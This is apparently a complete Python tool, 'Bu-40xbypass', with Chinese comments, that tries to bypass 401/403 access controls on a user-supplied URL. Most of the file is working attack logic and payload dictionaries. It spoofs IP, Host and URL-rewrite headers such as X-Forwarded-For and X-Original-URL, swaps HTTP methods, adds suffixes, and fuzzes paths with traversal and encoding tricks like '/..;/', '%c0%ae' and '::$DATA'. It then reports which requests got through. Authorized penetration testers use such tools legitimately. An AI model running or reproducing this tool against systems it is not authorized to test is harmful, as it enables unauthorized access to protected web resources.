from rich.console import Console
from urllib.parse import urlparse
import requests

class Bypass:
    url = ""
    scheme = ""
    netloc = ""
    path = ""
    timeout = 5
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36',
    }
    # fuzz字典=========================================================================================
    # 1.修改请求方法
    method_list = ["GET", "POST", "PUT", "TRACE", "PURGE", "CONNECT", "PROPFIND", "PATCH", "MOVE"]
    # 2.修改请求ip
    ip_list = [
        "*", "0", "0.0.0.0", "0177.0000.0000.0001", "0177.1", "0x7F000001", "10.0.0.0",
        "10.0.0.1", "127.0.0.1", "127.0.0.1:443", "127.0.0.1:80", "127.1", "172.16.0.0",
        "172.16.0.1", "172.17.0.1", "192.168.0.2", "192.168.1.0", "192.168.1.1",
        "2130706433", "8.8.8.8", "localhost", "localhost:443", "localhost:80", "norealhost", "null"
    ]
    # 3.Header伪造字典 - 按值类型分类
    # --- IP类型Header (值应为IP/内网IP) ---
    header_ip_list = [
        "CF-Connecting-IP", "Client-IP", "Cluster-Client-IP", "True-Client-IP", "X-Client-IP",
        "X-Custom-IP-Authorization", "X-Forward-For", "X-Forwarded-For", "X-Forwarded-For-Ip",
        "X-Forwarder-For", "X-Originating-IP", "X-ProxyUser-Ip", "X-Real-IP", "X-Remote-IP", "X-True-IP"
    ]
    # --- Host类型Header (值应为主机名/域名) ---
    header_host_list = [
        "Access-Control-Allow-Origin", "Host", "Origin", "Profile", "Proxy-Host", "Referer", "Referrer",
        "X-Forwarded-Host", "X-Forwarded-Server", "X-Host", "X-HTTP-Host-Override", "X-WAP-Profile"
    ]
    # --- URL/Path类型Header (值应为完整URL或路径) ---
    header_url_list = [
        "Base-Url", "Destination", "Http-Url", "Proxy-Url", "Redirect", "Request-Uri",
        "Uri", "Url", "X-HTTP-DestinationURL", "X-Original-URL", "X-Proxy-Url", "X-Rewrite-URL"
    ]
    # 4.路径fuzz字典
    path_list = [
        # --- 符号与层级绕过 (Standardization) ---
        "/.", "/./", "./", "/..;/", "/..//", "/..%2f", "/..%5c", "/.%2e/", "/%2e%2e/",
        "/..%00/", "/..%0d/", "/..%ff/", "/..%5c..%5c", "/.;/", "/.;/", "/..;/",
        # --- 截断与干扰 (Truncation & Query) ---
        ";", ";/", ";/.", ";/..", "?", "??", "???", "?debug=1", "#", "#/", "%23", "%3f",
        ";x", ";x/", "/;foo=bar", "/?anything", "/??", "/&",
        # --- 编码类 (Encoding Bypass) ---
        "/%2e", "/%2e%2e", "/%2f", "/%2f%2f", "/%252f", "/%252f%252f",
        "/%c0%ae%c0%ae%c0%af", "/%ef%bc%8f", "/%20/", "/%09/", "/%0a/", "/%0d/",
        # --- Tomcat/Spring 特有 (Matrix Parameters) ---
        ";jsessionid=123", "/..;/", "/.;/", "/;/", "/.;/..;/",
        # --- Windows/IIS 特有 ---
        "::$DATA", "/...", "/%20", "/%00", "/%1f", "\\..\\..\\"
    ]
    # 5.后缀fuzz字典
    suffix_list = [
    ".html", ".htm", ".php", ".php5", ".asp", ".aspx", ".jsp", ".jspa", ".jspf",
    ".json", ".xml", ".css", ".js", ".png", ".jpg", ".gif", ".ico", ".txt",
    ".bak", ".old", ".zip", ".tar.gz", ".config", ".conf", ".ini", ".log"
    ]
        

    # 设置目标URL
    def set_url(self):
        url = input("请输入目标URL：").strip()
        if not url:
            print("\033[31m[!] 目标URL不能为空！\033[0m")
            return False
        if not url.startswith(('http://', 'https://')):
            url = 'http://' + url
            print(f"\033[32m[*] 已自动添加协议头: {url}\033[0m")
        self.url = url
        return True
    
    # 解析url
    def parse_url(self):
        try:
            parsed = urlparse(self.url)
            self.scheme = parsed.scheme
            self.netloc = parsed.netloc
            self.path = parsed.path
        except:
            print("\033[31m[!] 目标URL解析失败！\033[0m")
            return False
        return True
    
    # 发送HTTP请求
    def send_request(self, method, url, headers, timeout=5):
        try:
            session = requests.Session()
            req = requests.Request(method, url, headers=headers)
            prepped = session.prepare_request(req)
            return session.send(prepped, timeout=timeout)
        except requests.exceptions.RequestException:
            return None
        
    # 判断是否绕过成功
    def is_bypassed(self, response):
        if response is None:
            return False
        return 200 <= response.status_code < 400

    # 伪造IP
    def bypass_by_ip(self, console, timeout=5):
        results = []
        for header in self.header_ip_list:
            for ip in self.ip_list:
                headers = self.headers.copy()
                headers[header] = ip

                for path_fuzz in [''] + self.path_list[:10]:
                    test_url = f"{self.scheme}://{self.netloc}{self.path}{path_fuzz}"
                    resp = self.send_request('GET', test_url, headers, timeout)

                    if self.is_bypassed(resp):
                        console.print(f"[green][+] 绕过成功! [{resp.status_code}] {header}: {ip} -> {test_url}[/green]")
                        results.append({
                            'type': 'ip',
                            'header': header,
                            'value': ip,
                            'url': test_url,
                            'status': resp.status_code
                        })
        return results

    # 伪造Host
    def bypass_by_host(self, console, timeout=5):
        results = []
        for header in self.header_host_list:
            for host_value in [self.netloc, 'localhost', '127.0.0.1', 'norealhost']:
                headers = self.headers.copy()
                headers[header] = host_value

                for path_fuzz in [''] + self.path_list[:10]:
                    test_url = f"{self.scheme}://{self.netloc}{self.path}{path_fuzz}"
                    resp = self.send_request('GET', test_url, headers, timeout)

                    if self.is_bypassed(resp):
                        console.print(f"[green][+] 绕过成功! [{resp.status_code}] {header}: {host_value} -> {test_url}[/green]")
                        results.append({
                            'type': 'host',
                            'header': header,
                            'value': host_value,
                            'url': test_url,
                            'status': resp.status_code
                        })
        return results
    
    # 伪造URL
    def bypass_by_url(self, console, timeout=5):
        results = []
        url_values = [self.url, self.path, f"/{self.path}", f"{self.netloc}{self.path}"]
        for header in self.header_url_list:
            for url_value in url_values:
                headers = self.headers.copy()
                headers[header] = url_value

                resp = self.send_request('GET', self.url, headers, timeout)

                if self.is_bypassed(resp):
                    console.print(f"[green][+] 绕过成功! [{resp.status_code}] {header}: {url_value}[/green]")
                    results.append({
                        'type': 'url',
                        'header': header,
                        'value': url_value,
                        'url': self.url,
                        'status': resp.status_code
                    })
        return results

    # 混淆HTTP方法
    def bypass_by_method(self, console, timeout=5):
        results = []
        for method in self.method_list:
            if method == 'GET':
                continue

            resp = self.send_request(method, self.url, self.headers, timeout)

            if self.is_bypassed(resp):
                console.print(f"[green][+] 绕过成功! [{resp.status_code}] Method: {method}[/green]")
                results.append({
                    'type': 'method',
                    'method': method,
                    'url': self.url,
                    'status': resp.status_code
                })
        return results
    
    # 后缀混淆
    def bypass_by_suffix(self, console, timeout=5):
        results = []
        for suffix in self.suffix_list:
            test_url = f"{self.scheme}://{self.netloc}{self.path}{suffix}"
            resp = self.send_request('GET', test_url, self.headers, timeout)

            if self.is_bypassed(resp):
                console.print(f"[green][+] 绕过成功! [{resp.status_code}] Suffix: {suffix} -> {test_url}[/green]")
                results.append({
                    'type': 'suffix',
                    'suffix': suffix,
                    'url': test_url,
                    'status': resp.status_code
                })
        return results
    
    # 路径混淆（path前和path后）
    def bypass_by_path_fuzz(self, console, timeout=5):
        results = []
        for path_fuzz in self.path_list:
            test_url_before = f"{self.scheme}://{self.netloc}{path_fuzz}{self.path}"
            test_url_after = f"{self.scheme}://{self.netloc}{self.path}{path_fuzz}"
            
            resp_before = self.send_request('GET', test_url_before, self.headers, timeout)
            if self.is_bypassed(resp_before):
                console.print(f"[green][+] 绕过成功! [{resp_before.status_code}] Path(Before): {path_fuzz} -> {test_url_before}[/green]")
                results.append({
                    'type': 'path_before',
                    'fuzz': path_fuzz,
                    'url': test_url_before,
                    'status': resp_before.status_code
                })
            
            resp_after = self.send_request('GET', test_url_after, self.headers, timeout)
            if self.is_bypassed(resp_after):
                console.print(f"[green][+] 绕过成功! [{resp_after.status_code}] Path(After): {path_fuzz} -> {test_url_after}[/green]")
                results.append({
                    'type': 'path_after',
                    'fuzz': path_fuzz,
                    'url': test_url_after,
                    'status': resp_after.status_code
                })
        return results
    
    # 执行所有绕过检测
    def bypass_request(self, console, timeout=5):
        results = []
        if not self.parse_url():
            return results
        
        console.print("\n[*] 正在检测目标响应状态...", style="yellow")
        original_resp = self.send_request('GET', self.url, self.headers, timeout)
        
        if original_resp is None:
            console.print("[red][!] 无法连接到目标URL![/red]")
            return results
            
        original_status = original_resp.status_code
        console.print(f"[*] 目标响应状态码: {original_status}", style="cyan")
        
        if original_status < 400:
            console.print(f"[green][*] 目标状态码为 {original_status}，无需绕过![/green]")
            return results
            
        if original_status == 404:
            console.print(f"[yellow][*] 目标状态码为 404，目标可能不存在，跳过绕过检测![/yellow]")
            return results
            
        if original_status >= 500:
            console.print(f"[yellow][*] 目标状态码为 {original_status}，服务器错误，跳过绕过检测![/yellow]")
            return results
            
        console.print(f"[*] 目标状态码为 {original_status}，开始尝试绕过...", style="yellow")
        
        console.print("\n[*] 开始IP伪造检测...", style="cyan")
        results.extend(self.bypass_by_ip(console, timeout))
        
        console.print("\n[*] 开始Host伪造检测...", style="cyan")
        results.extend(self.bypass_by_host(console, timeout))
        
        console.print("\n[*] 开始URL伪造检测...", style="cyan")
        results.extend(self.bypass_by_url(console, timeout))
        
        console.print("\n[*] 开始HTTP方法混淆检测...", style="cyan")
        results.extend(self.bypass_by_method(console, timeout))
        
        console.print("\n[*] 开始后缀混淆检测...", style="cyan")
        results.extend(self.bypass_by_suffix(console, timeout))
        
        console.print("\n[*] 开始路径混淆检测...", style="cyan")
        results.extend(self.bypass_by_path_fuzz(console, timeout))
        
        if results:
            console.print(f"\n[green][+] 检测完成，共发现 {len(results)} 个绕过方案![/green]")
        else:
            console.print("\n[red][-] 检测完成，未发现有效绕过方案![/red]")
            
        return results

console = Console()
text=[
"\n",
"██████╗ ██╗   ██╗              ██╗  ██╗ ██████╗ ██╗  ██╗██████╗ ██╗   ██╗██████╗  █████╗ ███████╗███████╗",
"██╔══██╗██║   ██║              ██║  ██║██╔═████╗╚██╗██╔╝██╔══██╗╚██╗ ██╔╝██╔══██╗██╔══██╗██╔════╝██╔════╝",
"██████╔╝██║   ██║    █████╗    ███████║██║██╔██║ ╚███╔╝ ██████╔╝ ╚████╔╝ ██████╔╝███████║███████╗███████╗",
"██╔══██╗██║   ██║    ╚════╝    ╚════██║████╔╝██║ ██╔██╗ ██╔══██╗  ╚██╔╝  ██╔═══╝ ██╔══██║╚════██║╚════██║",
"██████╔╝╚██████╔╝                   ██║╚██████╔╝██╔╝ ██╗██████╔╝   ██║   ██║     ██║  ██║███████║███████║",
"╚═════╝  ╚═════╝                    ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚═════╝    ╚═╝   ╚═╝     ╚═╝  ╚═╝╚══════╝╚══════╝",
"—————————————————————————————— Bu-40xbypass v1.0.0 - 40x状态码绕过工具 ——————————————————————————————",
"[*] 项目地址:[blue]https://github.com/Bu7terf1y/Bu-40xbypass[/blue]",
"[*] By.Bu7terf1y"
]
# 起始颜色（浅粉）
start = (255, 182, 193)   # light pink
# 结束颜色（深紫）
end = (128, 0, 128)       # purple

lines = len(text)

for i, line in enumerate(text):
    # 线性插值
    r = int(start[0] + (end[0] - start[0]) * i / (lines - 1))
    g = int(start[1] + (end[1] - start[1]) * i / (lines - 1))
    b = int(start[2] + (end[2] - start[2]) * i / (lines - 1))
    console.print(line, style=f"rgb({r},{g},{b})", highlight=False)

bypass = Bypass()

while True:
    print("\n==============================================================================================")
    choice = input(f"请输入1.设置目标URL并开始绕过检测 2.设置超时时间(当前:{bypass.timeout}s) 3.退出:").strip()
    if choice == "1":
        bypass.url = ""
        if bypass.set_url():
            bypass.bypass_request(console, bypass.timeout)
    elif choice == "2":
        try:
            timeout = input("请输入超时时间(秒):").strip()
            if timeout:
                bypass.timeout = int(timeout)
                print(f"\033[32m[*] 超时时间已设置为:{bypass.timeout}s\033[0m")
        except ValueError:
            print("\033[31m[!] 输入错误!请输入数字!\033[0m")
    elif choice == "3":
        print("\033[33m[+] 程序退出!\033[0m")
        break
    else:
        print("\033[31m[!] 输入错误!请输入1、2或3!\033[0m")